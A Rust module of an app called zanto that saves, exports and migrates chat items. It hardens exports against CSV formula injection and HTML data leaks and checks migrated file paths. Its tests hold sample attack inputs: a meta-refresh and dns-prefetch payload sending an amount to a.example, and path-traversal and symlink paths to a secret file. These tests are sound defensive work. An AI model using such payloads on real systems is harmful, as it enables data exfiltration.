//! The Library (spec 05): what is saved from chats, and the pictures of chats. Everything is in
//! zanto's database. What comes from a model or the window is checked here before it is kept.

use crate::chat::{Block, BlockKind, BlockOrigin};
use crate::store::{Store, StoreError};
use base64::Engine;
use base64::engine::general_purpose::STANDARD;
use rusqlite::{OptionalExtension, Row, params};
use serde::Serialize;
use serde_json::{Map, Value, json};
use std::path::Path;

pub const MOST_ITEM: usize = 10 * 1024 * 1024;
pub const MOST_PICTURE: usize = 20 * 1024 * 1024;
const PICTURES: [&str; 4] = ["image/jpeg", "image/png", "image/gif", "image/webp"];

/// A kind of the Library, as it is stored and as the window names it.
pub const KINDS: [&str; 8] = [
    "text", "html", "table", "chart", "metric", "list", "facts", "image",
];

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Item {
    pub id: i64,
    pub title: String,
    pub kind: String,
    pub origin: BlockOrigin,
    pub as_of: Option<String>,
    pub updated_at: i64,
    pub has_finance: bool,
    pub chat_id: Option<String>,
    #[serde(skip)]
    pub from_web: bool,
}

#[derive(Debug, Clone)]
pub struct New {
    pub title: String,
    pub kind: String,
    /// A string for text, html and image (base64), else the data of the card.
    pub content: Value,
    pub chat_id: Option<String>,
    pub origin: BlockOrigin,
    pub as_of: Option<String>,
    pub has_finance: bool,
    pub from_web: bool,
}

pub fn base64_of(bytes: &[u8]) -> String {
    STANDARD.encode(bytes)
}

// ── Shapes and limits ────────────────────────────────────────────────────────

fn texts(value: &Value, most: usize, what: &str) -> Result<usize, String> {
    let all = value.as_array().ok_or(format!("{what} must be an array"))?;
    if all.len() > most {
        return Err(format!(
            "{what} has {}, at most {most} are allowed",
            all.len()
        ));
    }
    Ok(all.len())
}

fn text_field(item: &Value, key: &str) -> Result<(), String> {
    item[key]
        .is_string()
        .then_some(())
        .ok_or(format!("each needs a text \"{key}\""))
}

fn cell(value: &Value) -> bool {
    value.is_string() || value.is_number() || value.is_null()
}

/// Whether `data` of a card of this kind has the right shape and size. The error is one
/// sentence for the model.
pub fn check(kind: &str, data: &Value) -> Result<(), String> {
    match kind {
        "table" => {
            texts(&data["columns"], 20, "columns")?;
            let columns = data["columns"].as_array().unwrap();
            if columns.is_empty() {
                return Err("a table needs at least one column".into());
            }
            for column in columns {
                text_field(column, "key")?;
                text_field(column, "label")?;
            }
            texts(&data["rows"], 500, "rows")?;
            for row in data["rows"].as_array().unwrap() {
                let row = row.as_object().ok_or("each row must be an object")?;
                if !row.values().all(cell) {
                    return Err("each cell must be a text or a number".into());
                }
            }
        }
        "chart" => {
            let kind = data["type"].as_str().unwrap_or_default();
            if !["line", "bar", "area", "pie"].contains(&kind) {
                return Err("type must be line, bar, area or pie".into());
            }
            let points = texts(&data["labels"], 500, "labels")?;
            if !data["labels"]
                .as_array()
                .unwrap()
                .iter()
                .all(Value::is_string)
            {
                return Err("labels must be texts".into());
            }
            texts(&data["series"], 12, "series")?;
            let series = data["series"].as_array().unwrap();
            if series.is_empty() {
                return Err("a chart needs at least one series".into());
            }
            for s in series {
                text_field(s, "name")?;
                let values = s["values"].as_array().ok_or("values must be an array")?;
                if values.len() != points {
                    return Err("each series needs one value for each label".into());
                }
                if !values.iter().all(|v| v.is_number() || v.is_null()) {
                    return Err("values must be numbers".into());
                }
            }
        }
        "metric" | "facts" => {
            let most = if kind == "metric" { 12 } else { 100 };
            texts(&data["items"], most, "items")?;
            for item in data["items"].as_array().unwrap() {
                text_field(item, "label")?;
                if !(item["value"].is_string() || item["value"].is_number()) {
                    return Err("each needs a \"value\"".into());
                }
                if !(item["note"].is_string() || item["note"].is_null()) {
                    return Err("a note must be a text".into());
                }
            }
        }
        "list" => {
            texts(&data["items"], 200, "items")?;
            if !data["items"]
                .as_array()
                .unwrap()
                .iter()
                .all(Value::is_string)
            {
                return Err("items must be texts".into());
            }
        }
        "text" | "html" => {
            let (most, name) = match kind {
                "text" => (200 * 1024, "200 KB"),
                _ => (1024 * 1024, "1 MB"),
            };
            let text = data.as_str().ok_or("data must be a text")?;
            if text.len() > most {
                return Err(format!("the text is larger than {name}"));
            }
        }
        "image" => {
            data.as_str().ok_or("a picture must be base64 text")?;
        }
        _ => return Err(format!("there is no kind {kind}")),
    }
    if data.to_string().len() > MOST_ITEM {
        return Err("this is larger than 10 MB".into());
    }
    Ok(())
}

pub fn kind_name(kind: BlockKind) -> String {
    json!(kind).as_str().unwrap_or_default().to_string()
}

fn table(columns: &[(&str, &str, &str)], rows: Vec<Value>) -> (String, Value) {
    let columns: Vec<Value> = columns
        .iter()
        .map(|(key, label, align)| json!({"key": key, "label": label, "align": align}))
        .collect();
    (
        "table".to_string(),
        json!({"columns": columns, "rows": rows}),
    )
}

/// The cards that only zanto makes are kept as tables.
pub fn as_saved(block: &Block) -> Option<(String, Value)> {
    let data = &block.data;
    let list = |v: &Value| v.as_array().cloned().unwrap_or_default();
    match block.kind {
        BlockKind::Change => None,
        BlockKind::MonthSummary => {
            let row = |name: &Value, now: &Value, before: &Value| json!({"name": name, "amount": now, "before": before});
            let previous = &data["previous"];
            let mut rows = vec![
                row(&json!("Income"), &data["income"], &previous["income"]),
                row(&json!("Spent"), &data["spent"], &previous["spent"]),
                row(&json!("Left over"), &data["net"], &previous["net"]),
            ];
            rows.extend(
                list(&data["categories"])
                    .iter()
                    .map(|c| row(&c["name"], &c["amount"], &c["previous"])),
            );
            let currency = data["currency"].as_str().unwrap_or_default();
            let amount = format!("Amount ({currency})");
            Some(table(
                &[
                    ("name", "", "left"),
                    ("amount", &amount, "right"),
                    ("before", "Month before", "right"),
                ],
                rows,
            ))
        }
        BlockKind::Transactions => {
            let rows = list(&data["rows"]).into_iter().map(|t| {
                let sign = if t["direction"] == "out" { -1.0 } else { 1.0 };
                json!({"date": t["date"], "name": t["name"],
                    "amount": t["amount"].as_f64().map(|a| a * sign),
                    "currency": t["currency"], "category": t["category"]})
            });
            Some(table(
                &[
                    ("date", "Date", "left"),
                    ("name", "Name", "left"),
                    ("amount", "Amount", "right"),
                    ("currency", "Currency", "left"),
                    ("category", "Category", "left"),
                ],
                rows.collect(),
            ))
        }
        kind => Some((kind_name(kind), data.clone())),
    }
}

// ── Saved as a file ──────────────────────────────────────────────────────────

/// A spreadsheet runs a cell that starts like a formula.
fn csv_cell(value: &Value) -> String {
    let text = match value {
        Value::String(s) if s.starts_with(['=', '+', '-', '@', '\t', '\r']) => format!("'{s}"),
        Value::String(s) => s.clone(),
        Value::Null => String::new(),
        other => other.to_string(),
    };
    match text.contains([',', '"', '\n', '\r']) {
        true => format!("\"{}\"", text.replace('"', "\"\"")),
        false => text,
    }
}

fn csv(rows: Vec<Vec<Value>>) -> Vec<u8> {
    let line = |row: &Vec<Value>| row.iter().map(csv_cell).collect::<Vec<_>>().join(",");
    let mut out = rows.iter().map(line).collect::<Vec<_>>().join("\n");
    out.push('\n');
    out.into_bytes()
}

/// The start of an exported page that can hold amounts.
const GUARD: &str = "<meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; style-src 'unsafe-inline'; img-src data:; font-src data:; form-action 'none'; base-uri 'none'\">\n\
    <meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">\n";

/// `what` in lower case, without other characters than ASCII.
fn replace_any_case(text: &str, what: &str, with: &str) -> String {
    let lower = text.to_ascii_lowercase();
    let (mut out, mut done) = (String::with_capacity(text.len()), 0);
    for (at, _) in lower.match_indices(what) {
        out.push_str(&text[done..at]);
        out.push_str(with);
        done = at + what.len();
    }
    out + &text[done..]
}

/// The ending of the file name, and the bytes.
pub fn export(
    kind: &str,
    content: &Value,
    has_finance: bool,
) -> Result<(&'static str, Vec<u8>), String> {
    check(kind, content)?;
    let list = |v: &Value| v.as_array().cloned().unwrap_or_default();
    let text = content.as_str().unwrap_or_default();
    Ok(match kind {
        "text" => ("md", text.into()),
        "html" => {
            // Opened in a browser it must not run or send anything either, if it can hold amounts.
            let page = match has_finance {
                // The policy stops neither `<meta http-equiv=refresh>` nor `<link rel=dns-prefetch>`.
                true => {
                    let text = replace_any_case(text, "http-equiv", "data-removed");
                    format!("{GUARD}{}", replace_any_case(&text, "<link", "<x-link"))
                }
                false => text.to_string(),
            };
            ("html", page.into_bytes())
        }
        "table" => {
            let columns = list(&content["columns"]);
            let head = columns.iter().map(|c| c["label"].clone()).collect();
            let rows = list(&content["rows"]);
            let body = rows.iter().map(|r| {
                columns
                    .iter()
                    .map(|c| r[c["key"].as_str().unwrap_or_default()].clone())
                    .collect()
            });
            ("csv", csv(std::iter::once(head).chain(body).collect()))
        }
        "chart" => {
            let series = list(&content["series"]);
            let head = std::iter::once(json!("")).chain(series.iter().map(|s| s["name"].clone()));
            let labels = list(&content["labels"]);
            let body = labels.iter().enumerate().map(|(i, label)| {
                std::iter::once(label.clone())
                    .chain(series.iter().map(|s| s["values"][i].clone()))
                    .collect()
            });
            (
                "csv",
                csv(std::iter::once(head.collect()).chain(body).collect()),
            )
        }
        "metric" | "facts" => {
            let items = list(&content["items"]);
            let rows = items
                .iter()
                .map(|i| vec![i["label"].clone(), i["value"].clone(), i["note"].clone()]);
            ("csv", csv(rows.collect()))
        }
        "list" => {
            let items = list(&content["items"]);
            let lines = items
                .iter()
                .map(|i| format!("- {}\n", i.as_str().unwrap_or_default()));
            ("md", lines.collect::<String>().into_bytes())
        }
        _ => {
            let bytes = STANDARD
                .decode(text)
                .map_err(|_| "This picture is damaged.")?;
            let ending = match bytes.as_slice() {
                [0x89, b'P', ..] => "png",
                [b'G', b'I', b'F', ..] => "gif",
                [b'R', b'I', b'F', b'F', ..] => "webp",
                [b'<', ..] => "svg",
                _ => "jpg",
            };
            (ending, bytes)
        }
    })
}

// ── The database ─────────────────────────────────────────────────────────────

const ITEM: &str = "id, title, kind, origin, as_of, updated_at, has_finance, chat_id, from_web";

fn item(r: &Row<'_>) -> rusqlite::Result<Item> {
    Ok(Item {
        id: r.get(0)?,
        title: r.get(1)?,
        kind: r.get(2)?,
        origin: match r.get::<_, String>(3)?.as_str() {
            "app" => BlockOrigin::App,
            _ => BlockOrigin::Assistant,
        },
        as_of: r.get(4)?,
        updated_at: r.get(5)?,
        has_finance: r.get(6)?,
        chat_id: r.get(7)?,
        from_web: r.get(8)?,
    })
}

fn gone() -> StoreError {
    StoreError::NotFound("this saved item".into())
}

fn one_line(title: &str) -> String {
    let title = title.split_whitespace().collect::<Vec<_>>().join(" ");
    let title: String = title.chars().take(200).collect();
    match title.is_empty() {
        true => "Untitled".into(),
        false => title,
    }
}

impl Store {
    /// Never replaces anything: a title that is there already gets a number.
    pub fn save_item(&self, new: New) -> Result<Item, String> {
        check(&new.kind, &new.content)?;
        let content = match &new.content {
            Value::String(text) => text.clone(),
            data => data.to_string(),
        };
        let mime = match new.kind.as_str() {
            "text" => "text/markdown",
            "html" => "text/html",
            "image" => "image/*",
            _ => "application/json",
        };
        let origin = match new.origin {
            BlockOrigin::App => "app",
            BlockOrigin::Assistant => "assistant",
        };
        let wanted = one_line(&new.title);
        let now = crate::time::unix_now() as i64;
        let conn = self.conn();
        let taken = |title: &str| {
            conn.query_row(
                "SELECT 1 FROM library WHERE title = ?1 AND deleted_at IS NULL",
                [title],
                |_| Ok(()),
            )
            .optional()
            .map(|found| found.is_some())
        };
        let text = |e: rusqlite::Error| e.to_string();
        let mut title = wanted.clone();
        let mut number = 1;
        while taken(&title).map_err(text)? {
            number += 1;
            title = format!("{wanted} {number}");
        }
        conn.execute(
            "INSERT INTO library (title, kind, content, mime, chat_id, has_finance, from_web,
                 origin, as_of, created_at, updated_at)
             VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, ?10)",
            params![
                title,
                new.kind,
                content,
                mime,
                new.chat_id,
                new.has_finance,
                new.from_web,
                origin,
                new.as_of,
                now
            ],
        )
        .map_err(text)?;
        let id = conn.last_insert_rowid();
        let sql = format!("SELECT {ITEM} FROM library WHERE id = ?1");
        conn.query_row(&sql, [id], item).map_err(text)
    }

    /// Newest first, and how many there are.
    pub fn list_items(
        &self,
        search: Option<&str>,
        kind: Option<&str>,
        offset: usize,
        limit: usize,
    ) -> Result<(Vec<Item>, usize), StoreError> {
        let like = search.filter(|s| !s.is_empty()).map(|s| {
            let s = s
                .replace('\\', "\\\\")
                .replace('%', "\\%")
                .replace('_', "\\_");
            format!("%{s}%")
        });
        let found =
            "FROM library WHERE deleted_at IS NULL AND (?1 IS NULL OR title LIKE ?1 ESCAPE '\\'
            OR (kind <> 'image' AND content LIKE ?1 ESCAPE '\\')) AND (?2 IS NULL OR kind = ?2)";
        let conn = self.conn();
        let total: i64 = conn.query_row(
            &format!("SELECT count(*) {found}"),
            params![like, kind],
            |r| r.get(0),
        )?;
        let mut stmt = conn.prepare(&format!(
            "SELECT {ITEM} {found} ORDER BY updated_at DESC, id DESC LIMIT ?3 OFFSET ?4"
        ))?;
        let rows = stmt.query_map(
            params![like, kind, limit.min(200) as i64, offset as i64],
            item,
        )?;
        Ok((rows.collect::<Result<_, _>>()?, total as usize))
    }

    /// The item and its content.
    pub fn read_item(&self, id: i64) -> Result<(Item, Value), StoreError> {
        let sql =
            format!("SELECT {ITEM}, content FROM library WHERE id = ?1 AND deleted_at IS NULL");
        let found = self
            .conn()
            .query_row(&sql, [id], |r| Ok((item(r)?, r.get::<_, String>(9)?)))
            .optional()?;
        let (item, text) = found.ok_or_else(gone)?;
        let content = match item.kind.as_str() {
            "text" | "html" | "image" => Value::String(text),
            _ => serde_json::from_str(&text)?,
        };
        Ok((item, content))
    }

    fn change_item(&self, sql: &str, values: &[&dyn rusqlite::ToSql]) -> Result<(), StoreError> {
        match self.conn().execute(sql, values)? {
            0 => Err(gone()),
            _ => Ok(()),
        }
    }

    pub fn rename_item(&self, id: i64, title: &str) -> Result<(), StoreError> {
        let now = crate::time::unix_now() as i64;
        self.change_item(
            "UPDATE library SET title = ?2, updated_at = ?3 WHERE id = ?1 AND deleted_at IS NULL",
            &[&id, &one_line(title), &now],
        )
    }

    pub fn trash_item(&self, id: i64) -> Result<(), StoreError> {
        let now = crate::time::unix_now() as i64;
        self.change_item(
            "UPDATE library SET deleted_at = ?2 WHERE id = ?1",
            &[&id, &now],
        )
    }

    pub fn restore_item(&self, id: i64) -> Result<(), StoreError> {
        self.change_item("UPDATE library SET deleted_at = NULL WHERE id = ?1", &[&id])
    }

    /// A card that zanto itself made in this chat, with exactly this data.
    pub fn app_card(&self, chat_id: &str, data: &Value) -> Result<Option<Block>, StoreError> {
        let cards = self.rows(chat_id)?.into_iter().filter_map(|r| r.meta);
        Ok(cards
            .filter_map(|meta| serde_json::from_value::<Vec<Block>>(meta["blocks"].clone()).ok())
            .flatten()
            .find(|b| b.origin == BlockOrigin::App && &b.data == data))
    }

    // ── Pictures of chats ──

    /// `data`: base64.
    pub fn save_picture(&self, mime: &str, data: &str) -> Result<i64, String> {
        if !PICTURES.contains(&mime) {
            return Err("zanto can't keep this kind of picture.".into());
        }
        let bytes = STANDARD
            .decode(data)
            .map_err(|_| "This picture is damaged.")?;
        if bytes.len() > MOST_PICTURE {
            return Err("This picture is larger than 20 MB.".into());
        }
        let conn = self.conn();
        conn.execute(
            "INSERT INTO chat_files (mime, bytes, created_at) VALUES (?1, ?2, ?3)",
            params![mime, bytes, crate::time::unix_now() as i64],
        )
        .map_err(|e| e.to_string())?;
        Ok(conn.last_insert_rowid())
    }

    /// The type, and the bytes as base64.
    pub fn picture(&self, id: i64) -> Result<Option<(String, String)>, StoreError> {
        let found = self
            .conn()
            .query_row(
                "SELECT mime, bytes FROM chat_files WHERE id = ?1",
                [id],
                |r| Ok((r.get::<_, String>(0)?, r.get::<_, Vec<u8>>(1)?)),
            )
            .optional()?;
        Ok(found.map(|(mime, bytes)| (mime, STANDARD.encode(bytes))))
    }

    /// The message with this picture was sent.
    pub fn claim_picture(&self, id: i64, chat_id: &str) -> Result<(), StoreError> {
        self.conn().execute(
            "UPDATE chat_files SET chat_id = ?2 WHERE id = ?1",
            params![id, chat_id],
        )?;
        Ok(())
    }

    /// Those that were never sent, from before `time`.
    pub fn drop_unsent_pictures(&self, time: i64) -> Result<(), StoreError> {
        self.conn().execute(
            "DELETE FROM chat_files WHERE chat_id IS NULL AND created_at < ?1",
            [time],
        )?;
        Ok(())
    }
}

// ── What a beta saved ────────────────────────────────────────────────────────

/// A file of the old folder, if it really lies in it and is small enough.
fn old_file(folder: &Path, rel: &str) -> Option<Vec<u8>> {
    let name = rel.strip_prefix("files/")?;
    if name.contains(['/', '\\']) || name.starts_with('.') {
        return None;
    }
    let files = folder.join("files").canonicalize().ok()?;
    // `files` itself may not be a link to elsewhere.
    if files != folder.canonicalize().ok()?.join("files") {
        return None;
    }
    let path = files.join(name).canonicalize().ok()?;
    let about = std::fs::metadata(&path).ok()?;
    if path.parent() != Some(files.as_path()) || !about.is_file() || about.len() > MOST_ITEM as u64
    {
        return None;
    }
    std::fs::read(path).ok()
}

/// Once, at the first start: the documents and pinned cards of a beta. Everything counts as
/// finance data and as from the web, because nobody knows where it came from. The old folder
/// stays untouched. The error says what was left behind.
pub fn take_over(store: &Store, data_folder: &Path, pinned: &[Value]) -> Result<(), String> {
    let mark = data_folder.join("library-taken-over");
    if mark.exists() {
        return Ok(());
    }
    let keep = |title: &str, kind: &str, content: Value| {
        store.save_item(New {
            title: title.into(),
            kind: kind.into(),
            content,
            chat_id: None,
            origin: BlockOrigin::Assistant,
            as_of: None,
            has_finance: true,
            from_web: true,
        })
    };
    for card in pinned {
        let title = card["title"].as_str().unwrap_or("Pinned card");
        let kind = card["component_id"].as_str().unwrap_or_default();
        let data = &card["data"];
        let fits = !["text", "html", "image"].contains(&kind) && check(kind, data).is_ok();
        let _ = match fits {
            true => keep(title, kind, data.clone()),
            false => keep(title, "text", format!("```json\n{data:#}\n```").into()),
        };
    }
    let folder = data_folder.join("artifacts");
    let mut broken = None;
    let index = match std::fs::read(folder.join("index.json")) {
        Ok(bytes) => {
            serde_json::from_slice::<Vec<Map<String, Value>>>(&bytes).unwrap_or_else(|_| {
                broken = Some(
                    "The list of your old documents can't be read. They stay in their folder."
                        .to_string(),
                );
                Vec::new()
            })
        }
        Err(_) => Vec::new(),
    };
    for entry in index {
        let field = |key: &str| entry.get(key).and_then(Value::as_str).unwrap_or_default();
        let Some(bytes) = old_file(&folder, field("rel_path")) else {
            continue;
        };
        let (kind, content) = match field("kind") {
            "image" => ("image", STANDARD.encode(bytes)),
            "html" => ("html", String::from_utf8_lossy(&bytes).into_owned()),
            _ => ("text", String::from_utf8_lossy(&bytes).into_owned()),
        };
        // One that is too large stays where it is.
        let _ = keep(field("title"), kind, content.into());
    }
    std::fs::write(mark, "").map_err(|e| e.to_string())?;
    broken.map_or(Ok(()), Err)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn store() -> (Store, tempfile::TempDir) {
        let dir = tempfile::tempdir().unwrap();
        (Store::open_at(&dir.path().join("zanto.db")).unwrap(), dir)
    }

    fn new(title: &str, kind: &str, content: Value) -> New {
        New {
            title: title.into(),
            kind: kind.into(),
            content,
            chat_id: None,
            origin: BlockOrigin::Assistant,
            as_of: None,
            has_finance: false,
            from_web: false,
        }
    }

    #[test]
    fn each_limit_and_shape_is_named() {
        let rows =
            |n| json!({"columns": [{"key": "a", "label": "A"}], "rows": vec![json!({"a": 1}); n]});
        assert!(check("table", &rows(500)).is_ok());
        assert!(
            check("table", &rows(501))
                .unwrap_err()
                .contains("at most 500")
        );
        let column = json!({"key": "a", "label": "A"});
        assert!(check("table", &json!({"columns": vec![column; 21], "rows": []})).is_err());
        assert!(check("table", &json!({"columns": [], "rows": []})).is_err());
        let chart = |series: usize, values: usize| {
            json!({"type": "bar", "labels": ["x"],
            "series": vec![json!({"name": "s", "values": vec![1; values]}); series]})
        };
        assert!(check("chart", &chart(12, 1)).is_ok());
        assert!(check("chart", &chart(13, 1)).is_err() && check("chart", &chart(1, 2)).is_err());
        let item = json!({"label": "a", "value": 1});
        assert!(check("metric", &json!({"items": vec![item.clone(); 13]})).is_err());
        assert!(check("facts", &json!({"items": vec![item; 101]})).is_err());
        assert!(check("list", &json!({"items": vec!["a"; 201]})).is_err());
        assert!(check("text", &json!("a".repeat(200 * 1024 + 1))).is_err());
        assert!(check("html", &json!("a".repeat(1024 * 1024 + 1))).is_err());
        assert!(check("change", &json!({})).is_err());
    }

    #[test]
    fn saved_twice_is_two_items_and_delete_can_be_undone() {
        let (store, _dir) = store();
        let one = store
            .save_item(new("Plan", "text", json!("first 100%")))
            .unwrap();
        let two = store
            .save_item(new("Plan", "text", json!("second")))
            .unwrap();
        assert_eq!((one.title.as_str(), two.title.as_str()), ("Plan", "Plan 2"));
        assert_eq!(store.read_item(one.id).unwrap().1, json!("first 100%"));
        assert_eq!(store.list_items(Some("0%"), None, 0, 50).unwrap().1, 1);
        store.rename_item(two.id, " Other\nname ").unwrap();
        assert_eq!(store.read_item(two.id).unwrap().0.title, "Other name");
        store.trash_item(one.id).unwrap();
        assert!(store.read_item(one.id).is_err());
        assert_eq!(store.list_items(None, Some("text"), 0, 50).unwrap().1, 1);
        store.restore_item(one.id).unwrap();
        assert_eq!(store.list_items(None, None, 1, 1).unwrap().0.len(), 1);
    }

    #[test]
    fn a_csv_cell_is_never_a_formula() {
        let data = json!({"columns": [{"key": "a", "label": "A"}, {"key": "b", "label": "B, c"}],
            "rows": [{"a": "=1+1", "b": -5}]});
        let (ending, bytes) = export("table", &data, false).unwrap();
        assert_eq!(
            (ending, String::from_utf8(bytes).unwrap()),
            ("csv", "A,\"B, c\"\n'=1+1,-5\n".into())
        );
        let page = export("html", &json!("<p>"), true).unwrap().1;
        assert!(
            String::from_utf8(page)
                .unwrap()
                .contains("default-src 'none'")
        );
        // Neither may send an amount out when the saved page is opened.
        let leaks = "<META HTTP-EQUIV=refresh content='0;url=https://a.example/?500'>\
                     <LiNk rel=dns-prefetch href=//500.a.example><p>\u{130}ok";
        let page = export("html", &json!(leaks), true).unwrap().1;
        let page = String::from_utf8(page).unwrap();
        let own = page.strip_prefix(GUARD).unwrap().to_lowercase();
        assert!(
            !own.contains("http-equiv") && !own.contains("<link"),
            "{own}"
        );
        assert!(page.contains("form-action 'none'") && page.ends_with("<p>\u{130}ok"));
    }

    #[test]
    fn pictures_are_kept_once_and_unsent_ones_go() {
        let (store, _dir) = store();
        assert!(store.save_picture("image/svg+xml", "AAAA").is_err());
        let sent = store.save_picture("image/png", "AAAA").unwrap();
        let unsent = store.save_picture("image/png", "AAAA").unwrap();
        store.claim_picture(sent, "1").unwrap();
        store.drop_unsent_pictures(i64::MAX).unwrap();
        assert_eq!(
            store.picture(sent).unwrap(),
            Some(("image/png".into(), "AAAA".into()))
        );
        assert_eq!(store.picture(unsent).unwrap(), None);
    }

    #[test]
    #[cfg(unix)]
    fn only_good_old_documents_are_taken_over_once() {
        let (store, dir) = store();
        let data = dir.path().join("data");
        let files = data.join("artifacts/files");
        std::fs::create_dir_all(&files).unwrap();
        let outside = dir.path().join("secret.txt");
        std::fs::write(&outside, "secret").unwrap();
        std::fs::write(files.join("good.md"), "# Good").unwrap();
        std::fs::write(files.join("big.md"), vec![b'a'; MOST_ITEM + 1]).unwrap();
        std::os::unix::fs::symlink(&outside, files.join("link.md")).unwrap();
        let entry =
            |title: &str, path: &str| json!({"title": title, "kind": "markdown", "rel_path": path});
        let index = json!([
            entry("Good", "files/good.md"),
            entry("Up", "files/../../x"),
            entry("Out", "../../secret.txt"),
            entry("Absolute", outside.to_str().unwrap()),
            entry("Link", "files/link.md"),
            entry("Big", "files/big.md"),
        ]);
        std::fs::write(data.join("artifacts/index.json"), index.to_string()).unwrap();
        let pinned = [json!({"component_id": "list", "title": "Pin", "data": {"items": ["a"]}})];
        take_over(&store, &data, &pinned).unwrap();
        take_over(&store, &data, &pinned).unwrap();
        let (items, total) = store.list_items(None, None, 0, 50).unwrap();
        let titles: Vec<_> = items.iter().map(|i| i.title.as_str()).collect();
        assert_eq!((total, titles), (2, vec!["Good", "Pin"]));
        assert!(items.iter().all(|i| i.has_finance && i.from_web));
        assert!(files.join("good.md").exists());

        let broken = dir.path().join("broken");
        std::fs::create_dir_all(broken.join("artifacts")).unwrap();
        std::fs::write(broken.join("artifacts/index.json"), "{").unwrap();
        assert!(take_over(&store, &broken, &[]).is_err());
        assert!(take_over(&store, &broken, &[]).is_ok());
    }
}
